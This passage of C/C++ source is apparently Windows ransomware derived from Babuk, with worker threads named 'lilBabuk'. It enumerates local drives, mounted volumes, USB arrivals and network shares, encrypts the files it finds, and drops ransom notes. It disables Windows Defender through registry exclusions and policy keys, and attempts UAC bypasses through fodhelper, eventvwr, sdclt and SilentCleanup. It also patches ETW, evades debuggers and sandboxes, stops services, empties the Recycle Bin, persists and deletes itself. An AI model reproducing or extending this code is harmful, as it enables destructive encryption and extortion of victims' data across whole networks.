                InterlockedDecrement(&g_pend); { char pb[24]; wsprintfA(pb, "PEND=%ld", g_pend); _mk(pb); }
            }
            else { int spin = 0; while (TRUE) { if ((path = _que_pop(&que_p, FALSE, &iError)) != 0) { find_files_recursive(path); _hfree(path); InterlockedDecrement(&g_pend); spin = 0; break; } if (InterlockedCompareExchange(&g_pend, 0, 0) == 0) break; if (++spin > 400) break; Sleep(1); } if (spin > 400) break; }

            for (DWORD b2 = 0; b2 < g_npools; b2++) {
            while ((path = _que_pop(&que_f[b2], FALSE, &iError)) != 0) {
                _encrypt_file(path);
                _hfree(path);
            }
            }
        }
    }
    else {
        DWORD myb = ((UINT_PTR)lpData - 2) % g_npools;
        while (TRUE) {
            while ((path = _que_pop(&que_h, FALSE, &iError)) != 0) { _encrypt_file(path); _hfree(path); }
            if ((path = _que_pop(&que_f[myb], TRUE, &iError)) != 0) { _encrypt_file(path); _hfree(path); }
            else break;
        }
    }
    ExitThread(0);
}

void enum_shares(LPCWSTR);

struct PROBE {
    WCHAR* p;
    HANDLE ev;
};
static DWORD WINAPI _probe_thread(LPVOID v) {
    PROBE* pr = (PROBE*)v;
    WCHAR* b = (WCHAR*)_halloc((lstrlenW(pr->p) + 4) * sizeof(WCHAR));
    if (b) {
        lstrcpyW(b, pr->p);
        lstrcatW(b, L"\\*");
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW(b, &fd);
        if (h != INVALID_HANDLE_VALUE) FindClose(h);
        _hfree(b);
    }
    _hfree(pr->p);
    SetEvent(pr->ev);
    CloseHandle(pr->ev);
    _hfree(pr);
    return 0;
}
static BOOL _reachable(LPCWSTR unc) {
    PROBE* pr = (PROBE*)_halloc(sizeof(PROBE));
    if (!pr) return TRUE;
    pr->p = (WCHAR*)_halloc((lstrlenW(unc) + 1) * sizeof(WCHAR));
    pr->ev = CreateEventW(0, TRUE, 0, 0);
    if (!pr->p || !pr->ev) return TRUE;
    lstrcpyW(pr->p, unc);
    HANDLE t = CreateThread(0, 0, _probe_thread, pr, 0, 0);
    if (!t) { _hfree(pr->p); CloseHandle(pr->ev); _hfree(pr); return TRUE; }
    DWORD w = WaitForSingleObject(pr->ev, 3000);
    CloseHandle(t);
    return w == WAIT_OBJECT_0;
}

void find_files_network(LPNETRESOURCEW netRes, int depth = 0) {
    if (depth > 6) return;
    HANDLE hEnum;
    DWORD cap = 1024 * 16;
    if (pWNetOpenEnumW(RESOURCE_GLOBALNET, RESOURCETYPE_ANY, RESOURCEUSAGE_ALL, netRes, &hEnum) == NO_ERROR) {
        LPNETRESOURCEW buf = (LPNETRESOURCEW)_halloc(cap);
        if (buf) {
            for (;;) {
                DWORD dwEntries = (DWORD)-1;
                DWORD cb = cap;
                DWORD r = pWNetEnumResourceW(hEnum, &dwEntries, buf, &cb);
                if (r == ERROR_MORE_DATA) {
                    LPNETRESOURCEW nb = (LPNETRESOURCEW)_halloc(cb);
                    if (!nb) break;
                    _hfree(buf); buf = nb; cap = cb;
                    continue;
                }
                if (r != NO_ERROR) break;
                for (DWORD i = 0; i < dwEntries; ++i) {
                    if ((buf[i].dwUsage & RESOURCEUSAGE_CONTAINER) == RESOURCEUSAGE_CONTAINER) {
                        if (buf[i].lpRemoteName && buf[i].lpRemoteName[0] == 92 && buf[i].lpRemoteName[1] == 92)
                            enum_shares(buf[i].lpRemoteName + 2);
                        find_files_network(&buf[i], depth + 1);
                    }
                    else if (buf[i].lpRemoteName && _reachable(buf[i].lpRemoteName)) {
                        _drop_note(buf[i].lpRemoteName);
                        find_paths_recursive(buf[i].lpRemoteName);
                    }
                }
                if (dwEntries == 0) break;
            }
            _hfree(buf);
        }
        pWNetCloseEnum(hEnum);
    }
}

void enum_shares(LPCWSTR addr) {
    PSHARE_INFO_1 BufPtr, p;
    DWORD er = 0, tr = 0, resume = 0, i, res;
    WCHAR unc[300];

    do
    {
        res = pNetShareEnum((LPWSTR)addr, 1, (LPBYTE*)&BufPtr, MAX_PREFERRED_LENGTH, &er, &tr, &resume);
        if (res == ERROR_SUCCESS || res == ERROR_MORE_DATA)
        {
            p = BufPtr;
            for (i = 1; i <= er; i++)
            {
                if (p->shi1_type == STYPE_DISKTREE || p->shi1_type == STYPE_SPECIAL) {
                    if (lstrlenW(p->shi1_netname) > 2 && lstrlenW(addr) + lstrlenW(p->shi1_netname) + 3 < 300 && lstrcmpW(p->shi1_netname, L"ADMIN$") != 0) {
                        lstrcpyW(unc, L"\\\\");
                        lstrcatW(unc, addr);
                        lstrcatW(unc, L"\\");
                        lstrcatW(unc, p->shi1_netname);
                        _drop_note(unc);
                        if (_reachable(unc)) find_paths_recursive(unc);
                    }
                }
                p++;
            }
            pNetApiBufferFree(BufPtr);
        }
    } while (res == ERROR_MORE_DATA);
}

void _processDrive(LPCWSTR root) {
    DWORD t = GetDriveTypeW(root);
    if (t == DRIVE_NO_ROOT_DIR || t == DRIVE_CDROM) return;
    WCHAR d[3]; d[0] = root[0]; d[1] = 58; d[2] = 0;
    if (t != DRIVE_REMOTE) {
        WCHAR b[8];
        lstrcpyW(b, L"\\\\?\\");
        b[4] = root[0];
        lstrcpyW(b + 5, L":");
        find_paths_recursive(b);
        return;
    }
    DWORD n = 260;
    if (WCHAR* u = (WCHAR*)_halloc(n * sizeof(WCHAR))) {
        if (pWNetGetConnectionW(d, u, &n) == NO_ERROR && _reachable(u)) find_paths_recursive(u);
        _hfree(u);
    }
}
void _enum_mounts() {
    WCHAR vn[MAX_PATH];
    HANDLE hv = FindFirstVolumeW(vn, MAX_PATH);
    if (hv == INVALID_HANDLE_VALUE) return;
    do {
        DWORD r = GetVolumePathNamesForVolumeNameW(vn, 0, 0, 0);
        if (!r) continue;
        WCHAR* pts = (WCHAR*)_halloc(r * sizeof(WCHAR));
        if (pts) {
            if (GetVolumePathNamesForVolumeNameW(vn, pts, r, 0)) {
                for (WCHAR* p = pts; *p; p += lstrlenW(p) + 1) {
                    if (!(lstrlenW(p) == 3 && p[1] == 58)) _processDrive(p);
                }
            }
            _hfree(pts);
        }
    } while (FindNextVolumeW(hv, vn, MAX_PATH));
    FindVolumeClose(hv);
}
static LRESULT CALLBACK _hotplug_proc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_DEVICECHANGE && w == DBT_DEVICEARRIVAL && l) {
        DEV_BROADCAST_VOLUME* dv = (DEV_BROADCAST_VOLUME*)l;
        if (dv->dbcv_devicetype == DBT_DEVTYP_VOLUME) {
            DWORD um = dv->dbcv_unitmask;
            for (int i = 0; i < 26; i++) {
                if (um & (1u << i)) {
                    WCHAR d[3]; d[0] = (WCHAR)(65 + i); d[1] = 58; d[2] = 0;
                    _processDrive(d);
                }
            }
        }
    }
    return DefWindowProcW(h, m, w, l);
}
static DWORD WINAPI _hotplug_thread(LPVOID) {
    WNDCLASSW wc;
    _memset(&wc, 0, sizeof(wc));
    wc.lpfnWndProc = _hotplug_proc;
    wc.hInstance = GetModuleHandleW(0);
    wc.lpszClassName = L"KOBOXHP";
    RegisterClassW(&wc);
    HWND hw = CreateWindowExW(0, L"KOBOXHP", L"", 0, 0, 0, 0, 0, 0, 0, wc.hInstance, 0);
    if (hw) {
        DEV_BROADCAST_VOLUME dv;
        _memset(&dv, 0, sizeof(dv));
        dv.dbcv_size = sizeof(dv);
        dv.dbcv_devicetype = DBT_DEVTYP_VOLUME;
        RegisterDeviceNotificationW(hw, &dv, DEVICE_NOTIFY_WINDOW_HANDLE);
        MSG msg;
        while (GetMessageW(&msg, 0, 0, 0) > 0) { TranslateMessage(&msg); DispatchMessageW(&msg); }
    }
    return 0;
}

void _install_persistence();
BOOL _is_elevated(); void _fodhelper_stage(const WCHAR*, const WCHAR*); void _fodhelper_clean();
BOOL _ran_this_boot();
void _mark_done();
void _strip_zone();
void _patch_etw();
void _announce(const char*, const WCHAR*);

static void _shell_back(void) { WCHAR p[512]; GetWindowsDirectoryW(p, 512); lstrcatW(p, L"\\explorer.exe"); for (int i = 0; i < 8; i++) { HANDLE s0 = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s0 != INVALID_HANDLE_VALUE) { PROCESSENTRY32W e0; e0.dwSize = sizeof(e0); BOOL f0 = FALSE; if (Process32FirstW(s0, &e0)) do { if (!lstrcmpiW(e0.szExeFile, L"explorer.exe")) { f0 = TRUE; break; } } while (Process32NextW(s0, &e0)); CloseHandle(s0); if (f0) return; } STARTUPINFOW si; PROCESS_INFORMATION pi; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); if (CreateProcessW(p, 0, 0, 0, 0, 0, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } for (int j = 0; j < 6; j++) { Sleep(400); HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s == INVALID_HANDLE_VALUE) break; PROCESSENTRY32W e; e.dwSize = sizeof(e); BOOL found = FALSE; if (Process32FirstW(s, &e)) do { if (!lstrcmpiW(e.szExeFile, L"explorer.exe")) { found = TRUE; break; } } while (Process32NextW(s, &e)); CloseHandle(s); if (found) return; } } }
static void _self_clean(void) { const WCHAR* cl = GetCommandLineW(); for (const WCHAR* p = cl; *p; p++) if (p[0]==45&&p[1]==110&&p[2]==111&&p[3]==100&&p[4]==101&&p[5]==108) return; WCHAR slf[1024]; if (!GetModuleFileNameW(0, slf, 1024)) return; BOOL keep = 0; const WCHAR* nd[2] = { L"\\Startup\\", _wsv }; for (int t = 0; t < 2 && !keep; t++) { int nl = lstrlenW(nd[t]); for (WCHAR* q = slf; *q; q++) { int j = 0; while (j < nl && q[j] && (q[j] == nd[t][j] || (q[j] | 32) == (nd[t][j] | 32))) j++; if (j == nl) { keep = 1; break; } } } WCHAR md[MAX_PATH]; if (GetTempPathW(MAX_PATH, md)) { lstrcatW(md, L"kobx.el"); DeleteFileW(md); } WCHAR d[MAX_PATH]; lstrcpyW(d, slf); WCHAR* b = d; for (WCHAR* q = d; *q; q++) if (*q == 92) b = q + 1; *b = 0; WCHAR k[MAX_PATH]; lstrcpyW(k, d); lstrcatW(k, L"ks"); lstrcatW(k, _curve); DeleteFileW(k); if (!keep) { WCHAR c[1200]; lstrcpyW(c, L"cmd.exe /c ping -n 45 127.0.0.1 >nul & del /f /q \""); lstrcatW(c, slf); lstrcatW(c, L"\""); STARTUPINFOW si; PROCESS_INFORMATION pi; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si); if (CreateProcessW(0, c, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } MoveFileExW(slf, 0, MOVEFILE_DELAY_UNTIL_REBOOT); } }
int _inject_self(void);
int _is_injected(void);
int _sandbox(void);
int _is_forced(void);
void _kill_recovery(void);
int _anti_debug();
void _delay_gate(void);
static char g_loga[MAX_PATH]; static void _mk(const char* s){ static char mp[MAX_PATH]; if(!mp[0]){ if(g_loga[0]) lstrcpyA(mp,g_loga); else { DWORD mn=GetTempPathA(MAX_PATH,mp); if(!mn) return; lstrcatA(mp,"st.log"); } } HANDLE h=CreateFileA(mp,FILE_APPEND_DATA,FILE_SHARE_READ|FILE_SHARE_WRITE,0,OPEN_ALWAYS,0,0);if(h!=INVALID_HANDLE_VALUE){DWORD w;WriteFile(h,s,(DWORD)lstrlenA(s),&w,0);WriteFile(h,"\n",1,&w,0);CloseHandle(h);}}
static DWORD WINAPI _bin_thread(LPVOID) { SHEmptyRecycleBinA(0, 0, SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND); return 0; }
static int _def_off(void) { const WCHAR* c = GetCommandLineW(); for (const WCHAR* p = c; *p; p++) { if (p[0]==45&&p[1]==110&&p[2]==111&&p[3]==100&&p[4]==101&&p[5]==102) return 1; } return 0; } /* -nodef */
static void _def_excl(void) {
    if (_def_off()) return; /* detection: the policy/tamper writes are the top Defender triggers - skip under -nodef */
    WCHAR slf[1024]; if (!GetModuleFileNameW(0, slf, 1024)) return;
    WCHAR dir[1024]; lstrcpyW(dir, slf); WCHAR* bn = dir; for (WCHAR* q = dir; *q; q++) if (*q == 92) bn = q + 1; *bn = 0;
    WCHAR stg[512]; stg[0] = 0; if (GetEnvironmentVariableW(L"ProgramData", stg, 512)) { lstrcatW(stg, L"\\"); lstrcatW(stg, ID_SVC); }
    HKEY k; DWORD z = 0; DWORD one = 1; HKEY hv[2] = { HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER };
    for (int h = 0; h < 2; h++) {
    if (pRegCreateKeyExW(hv[h], L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, dir, 0, REG_DWORD, (const BYTE*)&z, 4); if (stg[0]) pRegSetValueExW(k, stg, 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(hv[h], L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Processes", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, bn, 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(hv[h], L"SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Extensions", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, L"kobox", 0, REG_DWORD, (const BYTE*)&z, 4); pRegCloseKey(k); }
    if (pRegCreateKeyExW(hv[h], L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == ERROR_SUCCESS) { pRegSetValueExW(k, L"DisableRealtimeMonitoring", 0, REG_DWORD, (const BYTE*)&one, 4); pRegSetValueExW(k, L"DisableBehaviorMonitoring", 0, REG_DWORD, (const BYTE*)&one, 4); pRegSetValueExW(k, L"DisableIOAVProtection", 0, REG_DWORD, (const BYTE*)&one, 4); pRegCloseKey(k); }
    }
}
static void _def_excl(void);
static DWORD WINAPI _excl_thread(LPVOID) { _def_excl(); _mk("EXCL"); return 0; }
void _install_persistence(void);
const WCHAR* _persist_path(void);
static DWORD WINAPI _pers_thread(LPVOID) { _mem_initialize(); _install_persistence(); _mk("PERS"); return 0; }
static DWORD WINAPI _preamble_thread(LPVOID) { SetThreadPriority(GetCurrentThread(), THREAD_PRIORITY_BELOW_NORMAL); _stop_services(); _mk("SVC"); return 0; }
static WCHAR g_door_wd[1024]; static WCHAR g_door_mb[128];
static DWORD WINAPI _door_wait_thread(LPVOID) { BOOL el = 0; for (int r = 0; r < 2 && !el; r++) { if (r) { STARTUPINFOW sB; ZeroMemory(&sB, sizeof(sB)); sB.cb = sizeof(sB); PROCESS_INFORMATION pB; WCHAR cB[512]; lstrcpyW(cB, g_door_wd); lstrcatW(cB, L"eventvwr.exe"); if (CreateProcessW(0, cB, 0,0,0, CREATE_NO_WINDOW, 0,0, &sB, &pB)) { CloseHandle(pB.hThread); CloseHandle(pB.hProcess); } } for (int w = 0; w < 6 && !el; w++) { Sleep(250); _mk("W1"); HANDLE s9 = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0); if (s9 != INVALID_HANDLE_VALUE) { PROCESSENTRY32W e9; e9.dwSize = sizeof(e9); if (Process32FirstW(s9, &e9)) do { if (_prefix_ci(e9.szExeFile, g_door_mb, lstrlenW(g_door_mb)) && e9.th32ProcessID != GetCurrentProcessId()) { el = 1; break; } } while (Process32NextW(s9, &e9)); CloseHandle(s9); } } } _mk(el ? "ELFOUND" : "ELNONE"); return 0; }

void entry() { { HANDLE h0 = CreateFileW(L"C:\\m1.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); if (h0 != INVALID_HANDLE_VALUE) CloseHandle(h0); } { int na0 = 0; LPWSTR* av0 = CommandLineToArgvW(GetCommandLineW(), &na0); WCHAR* lf0 = argz_value(na0, av0, L"debug"); if (lf0) { _dbg_initialize(lf0); WideCharToMultiByte(CP_ACP,0,lf0,-1,g_loga,MAX_PATH,0,0); debug_mode = 1; QueryPerformanceFrequency((LARGE_INTEGER*)&g_qfreq); QueryPerformanceCounter((LARGE_INTEGER*)&g_t0); } } if (!debug_mode && _is_injected()) debug_mode = 1; _mk("START"); _blk_init(); { HANDLE h1 = CreateFileW(L"C:\\m2.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0); if (h1 != INVALID_HANDLE_VALUE) CloseHandle(h1); } _mk("BLK"); 
    { int na = 0; LPWSTR* av = CommandLineToArgvW(GetCommandLineW(), &na); _mk("ARGV");
    { const WCHAR* bare = 0; for (int i = 1; i < na; i++) if (av[i][0] != 45) { bare = av[i]; break; } if (bare) { WCHAR ep[1200]; lstrcpyW(ep, L"\""); lstrcatW(ep, bare); lstrcatW(ep, L"\""); ShellExecuteW(0, L"open", L"explorer.exe", ep, 0, SW_SHOWNORMAL); } }
      if (argz_option(na, av, L"note")) { _mem_initialize(); _announce(_note(), NOTE_FILE_NAME); ExitProcess(0); }
      _mk(_is_elevated() ? "ELEV" : "MED"); if (argz_option(na, av, L"nodoor")) g_door = 1; if (!_is_elevated() && !g_door) { if (argz_option(na, av, L"test")) g_test = 1;
          WCHAR slf[1024]; GetModuleFileNameW(0, slf, 1024); WCHAR _mb[128]; lstrcpyW(_mb, slf); { WCHAR* qq = _mb; for (WCHAR* z = _mb; *z; z++) if (*z == 92) qq = z + 1; lstrcpyW(_mb, qq); } for (WCHAR* z = _mb; *z; z++) if (*z == L'.') { *z = 0; break; } { char eb[8]; int L = lstrlenW(_mb); eb[0]='M'; eb[1]='B'; eb[2]=(char)(48+L/10); eb[3]=(char)(48+L%10); eb[4]=0; _mk(eb); }
          WCHAR args[1024]; args[0] = 0;
          for (int i = 1; i < na; i++) { if (av[i][0] == 45 && lstrcmpiW(av[i], L"-nodoor")) { lstrcatW(args, L" "); lstrcatW(args, av[i]); } }
          lstrcatW(args, L" \"%1\" -nodoor");
          _mk("FOD"); _fodhelper_stage(_persist_path(), args); _mk("FODOK");
          _mk("D1"); WCHAR wd[1024]; wd[0] = 0; UINT _r = GetSystemDirectoryW(wd, 1023); if (!_r || _r > 1022) lstrcpyW(wd, L"C:\\Windows\\System32"); lstrcatW(wd, L"\\"); _mk("D2");
          { const WCHAR* dn[] = { L"sdclt.exe", L"eventvwr.exe", L"mmc.exe", L"WSReset.exe", L"usoclient.exe", L"schtasks.exe", L"fodhelper.exe", L"dccw.exe" };
            const WCHAR* da[] = { L"/kickoffelev", L"", L"", L"", L"StartScan", L"/run /tn \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup /I", L"", L"" };
            _mk("DOORS"); for (int k = 0; k < 8; k++) { char kb[4]; kb[0]='K'; kb[1]=(char)(48+k); kb[2]=0; _mk(kb); WCHAR cc[1024]; lstrcpyW(cc, wd); lstrcatW(cc, dn[k]); if (da[k][0]) { lstrcatW(cc, L" "); lstrcatW(cc, da[k]); } STARTUPINFOW ss; ZeroMemory(&ss, sizeof(ss)); ss.cb = sizeof(ss); PROCESS_INFORMATION pp; if (CreateProcessW(0, cc, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &ss, &pp)) { CloseHandle(pp.hThread); CloseHandle(pp.hProcess); _mk("ok"); } else { _mk("no"); } } _mk("DOOREND"); };
       { lstrcpyW(g_door_wd, wd); lstrcpyW(g_door_mb, _mb); CreateThread(0, 0, _door_wait_thread, 0, 0, 0); } /* bug 12: never block on UAC outcome */
    _def_excl(); _misc_init(); _mk("MISC"); { char eb[8]; WCHAR* ex = _ext(); int en = lstrlenW(ex); eb[0] = (char)(48 + en / 10); eb[1] = (char)(48 + en % 10); eb[2] = 0; _mk(eb); }
      }
      { HANDLE hmx = OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX); if (!hmx) CreateMutexA(0, 0, VERSION_MUTEX); } _mk("MX"); SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);
      CreateThread(0, 0, _excl_thread, 0, 0, 0);
      { WCHAR mk[MAX_PATH]; if (GetTempPathW(MAX_PATH, mk)) { lstrcatW(mk, L"kobx.el"); HANDLE hm = CreateFileW(mk, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, 0); if (hm != INVALID_HANDLE_VALUE) CloseHandle(hm); } }
      if (argz_option(na, av, L"killonly")) { _mem_initialize(); _stop_services(); _stop_processes(); _mk("PROC"); ExitProcess(0); }
      if (argz_option(na, av, L"nodoor")) g_door = 1; if (argz_option(na, av, L"test")) g_test = 1; /* bug: -test was only honored on unelevated runs */
    }
    _mk("GATE"); { BOOL pd = 0; WCHAR m[1024]; if (GetModuleFileNameW(0, m, 1024)) { for (WCHAR* q = m; *q; q++) { if (q[0]==92 && (q[1]|32)==112 && (q[2]|32)==114 && (q[3]|32)==111 && (q[4]|32)==103 && (q[5]|32)==114 && (q[6]|32)==97 && (q[7]|32)==109 && (q[8]|32)==100 && (q[9]|32)==97 && (q[10]|32)==116 && (q[11]|32)==97) { pd = 1; break; } } } if (pd) _mk("PERSISTED"); { int g1 = 0; _mk("AD0"); g1 = _anti_debug(); _mk("AD1"); if (!g1) { _mk("SB0"); g1 = _sandbox(); _mk("SB1"); } if (g1) _mk("GATEHIT"); if (!_is_forced() && !pd && !_is_injected() && !g_test && g1) ExitProcess(0); } } _mk("ANALYSIS");
            { int pn = 0; LPWSTR* pav = CommandLineToArgvW(GetCommandLineW(), &pn); if (pav && !_is_injected() && !argz_option(pn, pav, L"nopersist")) CreateThread(0, 0, _pers_thread, 0, 0, 0); if (pav) LocalFree(pav); }
    { int nn = 0; LPWSTR* nv = CommandLineToArgvW(GetCommandLineW(), &nn); BOOL ni = nv && argz_option(nn, nv, L"noinj"); if (!ni && !_is_injected() && argz_option(nn, nv, L"inj") && _inject_self()) ExitProcess(0); _mk("INJ"); }
    { int q1 = _is_injected(); if (q1) _mk("INJD"); else { _mk("GATE"); _delay_gate(); _mk("DELAYED"); } } _mk("DELAY");
    ECRYPT_init(); _mk("ECRYPT");
    _mem_initialize();

    _mk("CTX"); if (hProv = gen_context()) { _mk("CTXOK"); { WCHAR kp[MAX_PATH]; DWORD dwq = 0; if (GetEnvironmentVariableW(L"ProgramData", kp, MAX_PATH)) { { static const unsigned char _kfb[] = {69,86,38,32,34,75,27,30,255}; WCHAR _kn[16]; for (int i = 0; i < sizeof(_kfb); i++) _kn[i] = (WCHAR)(_kfb[i] ^ (unsigned char)(0x2E + i * 11)); _kn[sizeof(_kfb)] = 0; lstrcatW(kp, L"\\"); lstrcatW(kp, _kn); } HANDLE kh = CreateFileW(kp, GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0); if (kh != INVALID_HANDLE_VALUE) { WriteFile(kh, m_publ, 32, &dwq, 0); CloseHandle(kh); } } }
        _strip_zone(); _mk("STRIP");
        _patch_etw(); _mk("ETW");
        /* hdr wipe disabled */
        int argc = 0;
        LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

        SetProcessShutdownParameters(0, 0); _lg("R ", (argc>1?argv[1]:L"NOARG"));

        if (WCHAR* logFile = argz_value(argc, argv, L"debug")) {
            { WCHAR* bs = logFile; for (WCHAR* bq = logFile; *bq; bq++) if (*bq == L'\\') bs = bq + 1; black[_countof(black) - 1] = bs; }

            _dbg_initialize(logFile); WideCharToMultiByte(CP_ACP,0,logFile,-1,g_loga,MAX_PATH,0,0);
            debug_mode = 1;
            QueryPerformanceFrequency((LARGE_INTEGER*)&g_qfreq);
            QueryPerformanceCounter((LARGE_INTEGER*)&g_t0);
        }

        
        if (WCHAR* tf = argz_value(argc, argv, L"testfile")) { _encrypt_file(tf); ExitProcess(0); }

        CreateThread(0, 0, _bin_thread, 0, 0, 0);
        CreateThread(0, 0, _preamble_thread, 0, 0, 0);

        SYSTEM_INFO lcSysInfo;
        GetSystemInfo(&lcSysInfo);
        DWORD dwNumberOfProcessors = lcSysInfo.dwNumberOfProcessors;

        WCHAR wd[MAX_PATH]; if (GetWindowsDirectoryW(wd, MAX_PATH)) g_io = _io_size(wd); if (g_io < 0x100000) g_io = 0x100000; /* bug 11 */
        DWORD dwNumberOfThreads = dwNumberOfProcessors;
        if (dwNumberOfThreads < 4) dwNumberOfThreads = 4;
        if (dwNumberOfThreads > 128) dwNumberOfThreads = 128;
        DWORD dwNumberOfThreadsDivideBy2 = dwNumberOfThreads / 2;

            g_npools = dwNumberOfThreadsDivideBy2 < 16 ? dwNumberOfThreadsDivideBy2 : 16;
            if (g_npools < 1) g_npools = 1;
            for (DWORD b2 = 0; b2 < g_npools; b2++) _que_initialize(&que_f[b2], dwNumberOfThreads * 16);
        _que_initialize(&que_h, dwNumberOfThreads * 16);
        _que_initialize(&que_p, 8192);

        HANDLE* hP_Threads = (HANDLE*)_halloc(dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));
        HANDLE* hF_Threads = (HANDLE*)_halloc(dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));

        if (hP_Threads && hF_Threads) {
            _memset((BYTE*)hP_Threads, 0, dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));
            _memset((BYTE*)hF_Threads, 0, dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));

            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                hP_Threads[i] = CreateThread(0, 0, lilBabuk, (LPVOID)1, 0, 0); SetThreadPriority(hP_Threads[i], THREAD_PRIORITY_NORMAL);
                hF_Threads[i] = CreateThread(0, 0, lilBabuk, (LPVOID)(UINT_PTR)(i + 2), 0, 0); SetThreadPriority(hF_Threads[i], THREAD_PRIORITY_NORMAL);
            }

            WCHAR* shares = argz_value(argc, argv, L"shares");
            WCHAR* paths = argz_value(argc, argv, L"paths"); _lg("G ", paths ? paths : L"NULLP");

            if (shares) {
                int count = 1;
                int len = lstrlenW(shares);
                for (int i = 0; i < len; i++) {
                    if (shares[i] == L',') {
                        shares[i] = L'\0';
                        count++;
                    }
                }
                do {
                    WCHAR* share = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(shares) + 1));
                    lstrcpyW(share, shares);
                    enum_shares(share);
                    _hfree(share);

                    shares += lstrlenW(shares) + 1;
                } while (--count);
            }
            
            if (paths) { _lg("A ", paths);
                int count = 1;
                int len = lstrlenW(paths);
                for (int i = 0; i < len; i++) {
                    if (paths[i] == L',') {
                        paths[i] = L'\0';
                        count++;
                    }
                }
                do {
                    WCHAR* path = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(paths) + 1));
                    lstrcpyW(path, paths);

                    if (lstrlenW(path) == 2 && path[1] == L':') {
                        _processDrive(path);
                    }
                    else {
                        find_paths_recursive(path);
                    }

                    _hfree(path);
                    paths += lstrlenW(paths) + 1;
                } while (--count);
            }
            
            if (paths == 0 && shares == 0) { if (!_is_forced() && _ran_this_boot()) goto end;
                if (!OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX))
                    CreateMutexA(0, 0, VERSION_MUTEX);
                else
                    goto end;

                LPNETRESOURCEW lpRes = 0;
                if (argz_option(argc, argv, L"sf") == 1) {
                    find_files_network(lpRes);
                }

                _load_hidden_partitions();
                WCHAR drvBuf[512];
                DWORD dl = GetLogicalDriveStringsW(511, drvBuf);
                if (dl) for (WCHAR* p = drvBuf; p < drvBuf + dl && *p; p += lstrlenW(p) + 1) _processDrive(p);
                CreateThread(0, 0, _hotplug_thread, 0, 0, 0);
                _enum_mounts();

                if (argz_option(argc, argv, L"sf") == 0) {
                    find_files_network(lpRes);
                }
            }
            _mark_done();
    if (!g_door) { WCHAR self[1024];
      if (!GetEnvironmentVariableW(L"ProgramData", self, 1024)) GetModuleFileNameW(0, self, 1024);
      else { lstrcatW(self, L"\\"); lstrcatW(self, ID_SVC); lstrcatW(self, L"\\"); lstrcatW(self, ID_DROP); }
      if (GetFileAttributesW(self) == INVALID_FILE_ATTRIBUTES) GetModuleFileNameW(0, self, 1024);
      WCHAR cl[1200]; lstrcpyW(cl, self); lstrcatW(cl, L" -note");
      STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
      PROCESS_INFORMATION pi;
      if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }

        end:;
            InterlockedIncrement(&g_pend);
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                if (i == 0 && !paths) { Sleep(250); /* bug 11 */ DWORD d2 = GetLogicalDrives(); for (WCHAR dk = L'A'; dk <= L'Z'; ++dk) { if (d2 & 1) { WCHAR b2[8]; lstrcpyW(b2, L"\\\\?\\"); lstrcpyW(b2 + 5, L":"); b2[4] = dk; DWORD ty = GetDriveTypeW(b2); if (ty != DRIVE_CDROM && ty != DRIVE_REMOTE) find_files_recursive(b2); } d2 >>= 1; } }
                _que_push(&que_p, 0, TRUE);
            }
            InterlockedDecrement(&g_pend);
            WaitForMultipleObjects(dwNumberOfThreadsDivideBy2, hP_Threads, TRUE, INFINITE);

            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                _que_push(&que_h, 0, TRUE);
            }
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                _que_push(&que_f[i % g_npools], 0, TRUE);
            }
            WaitForMultipleObjects(dwNumberOfThreadsDivideBy2, hF_Threads, TRUE, INFINITE);
